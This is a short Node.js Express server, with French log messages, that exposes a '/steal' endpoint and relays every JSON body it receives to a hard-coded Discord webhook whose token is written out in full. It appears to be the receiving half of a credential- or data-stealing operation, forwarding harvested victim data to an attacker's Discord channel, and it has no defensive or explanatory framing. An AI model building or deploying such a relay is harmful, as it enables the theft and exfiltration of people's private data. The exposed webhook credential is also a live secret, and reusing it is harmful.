const express = require('express');
const fetch = require('node-fetch');
const app = express();

app.use(express.json());

const WEBHOOK_URL = "https://discord.com/api/webhooks/1486344102428807188/huuza_ZEUFdngRA6_a0VGz8PDSldimM83OUTcnOjUmHwXMOH6w-m3jOAsnN_o8PhOMr0";
// -----------------------------------------------------

app.post('/steal', async (req, res) => {
  console.log('Données reçues !');
  try {
    const response = await fetch(WEBHOOK_URL, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(req.body)
    });
    if (response.ok) {
      console.log('Envoyé à Discord !');
      res.send('OK');
    } else {
      res.status(500).send('Erreur Discord');
    }
  } catch (e) {
    console.error(e);
    res.status(500).send('Erreur serveur');
  }
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Serveur en ligne sur le port ${PORT}`));
